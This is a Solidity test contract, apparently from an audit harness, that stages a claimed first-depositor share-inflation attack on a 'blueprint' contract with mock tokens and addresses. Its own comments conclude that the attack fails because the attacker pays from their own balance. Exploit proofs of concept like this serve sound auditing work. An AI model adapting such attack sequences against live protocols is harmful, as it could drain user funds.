// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9103_L09b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Normal admin setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund participants
        mockToken.mint(attacker, 300e18);
        mockToken.mint(victim, 100e18);

        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Step 1: attacker is first depositor with 1 wei
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        // Step 2: attacker donates to "inflate share price"
        address feeWallet = blueprint.feeCollectionWalletAddress();
        vm.prank(attacker);
        mockToken.transfer(feeWallet, 100e18);

        // Step 3: victim tops up 100e18
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Step 4: attacker attempts to extract victim's funds via createAgentWithToken
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            bytes32(uint256(1)),
            "base64Proposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        // Claimed harm: attacker should have profited from victim's top-up.
        // Reality: userTopUpMp is never consulted for payment; attacker paid from own balance.
        assertGt(attackerAfter, attackerBefore, "attacker did not profit from victim top-up");
    }
}

